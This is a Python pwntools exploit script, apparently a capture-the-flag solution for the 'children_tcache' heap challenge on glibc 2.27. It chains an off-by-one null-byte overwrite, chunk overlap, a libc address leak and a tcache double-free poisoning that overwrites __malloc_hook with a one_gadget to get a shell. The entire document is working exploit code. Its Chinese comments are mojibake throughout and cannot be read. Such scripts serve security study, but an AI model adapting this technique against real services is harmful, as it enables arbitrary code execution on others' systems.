from pwn import *

context(arch='amd64', os='linux', log_level='info')

p = process(['./ld-2.27.so', '--library-path', '.', './children_tcache'])
libc = ELF('./libc-2.27.so', checksec=False)

MENU = b'Your choice: '
SA, SB = 0xf8, 0x18


def add(size, data):
    p.sendlineafter(MENU, b'1')
    p.sendlineafter(b'Size:', str(size).encode())
    p.sendlineafter(b'Data:', data)


def show(idx):
    p.sendlineafter(MENU, b'2')
    p.sendlineafter(b'Index:', str(idx).encode())
    return p.recvline().rstrip(b'\n')


def delete(idx):
    p.sendlineafter(MENU, b'3')
    p.sendlineafter(b'Index:', str(idx).encode())


# ---------- 1. 鍒濆甯冨眬 A1 | B | A2 ----------
add(SA, b'A' * 0x10)          # 0 A1
add(SB, b'B' * 0x10)          # 1 B
add(SA, b'A' * 0x10)          # 2 A2

# ---------- 2. 濉弧 tcache[0x100] ----------
for _ in range(7):
    add(SA, b'C' * 0x8)       # 3~9
for i in range(3, 10):
    delete(i)

# ---------- 3. A1 杩?unsorted, B 杩?tcache[0x20] ----------
delete(0)
delete(1)

# ---------- 4. 鎵湴: 娓?0xda + 娓?prev_size 楂樹綅 ----------
for i in range(6):
    add(SB - i, b'B' * (SB - i))
    delete(0)

# ---------- 5. 浼€?prev_size=0x120, \0 娓呮帀 A2 鐨?PREV_INUSE ----------
add(SB - 6, b'B' * (SB - 8) + p16(SA + 8 + SB + 8))

# ---------- 6. free(A2) -> 鍚戝悗鍚堝苟鎴?0x220 ----------
delete(2)

# ---------- 7. 鍙栬蛋 tcache, 鍐嶄粠澶у潡鍒?0x100 ----------
for _ in range(7):
    add(SA, b'D' * 0x8)       # 1~7
add(SA, b'E' * 0x8)           # 8: 鍓╀綑 0x120 鎸?unsorted

# ---------- 8. 娉勬紡 libc ----------
raw = show(0)
leak = u64(raw[:6].ljust(8, b'\x00'))
libc_base = leak - 0x3ebca0
log.success('leak = %#x   libc_base = %#x', leak, libc_base)
assert libc_base & 0xfff == 0

# ---------- 9. 鏁寸悊妲戒綅 ----------
for i in range(1, 7):
    delete(i)
delete(8)
add(SA, b'HUE')               # 1
delete(7)
log.info('妲戒綅鏁寸悊瀹屾垚')

# ---------- 10. 鍐嶆鎷垮埌 B锛堟妸 0x120 鍐嶅垏鎴?0x20锛?---------
add(SB, b'doubler')           # 2: malloc(0x18) 浠?unsorted 鐨?0x120 閲屽垏
log.info('宸插啀娆℃嬁鍒?B')

# ---------- 11. 鍙岄噴鏀?-> tcache dup ----------
delete(0)
delete(2)

# ---------- 12. tcache poisoning -> __malloc_hook ----------
malloc_hook = libc_base + libc.sym['__malloc_hook']
one_gadget = libc_base + 0x4f3c2
log.info('__malloc_hook = %#x   one_gadget = %#x', malloc_hook, one_gadget)

add(SB, p64(malloc_hook))     # 杩欐 malloc 杩斿洖 B, 鍏?fd 琚啓鎴?malloc_hook
add(SB, b'x')                 # 杩欐 malloc 杩斿洖 B, tcache 澶村彉鎴?malloc_hook
add(SB, p64(one_gadget))      # 杩欐 malloc 杩斿洖 malloc_hook, 鍐欏叆 one_gadget

# ---------- 13. 瑙﹀彂 malloc ----------
p.sendlineafter(MENU, b'1')
p.sendlineafter(b'Size:', b'0x30')

p.sendline(b'echo PWNED; id')
print(p.recvrepeat(2))
p.close()

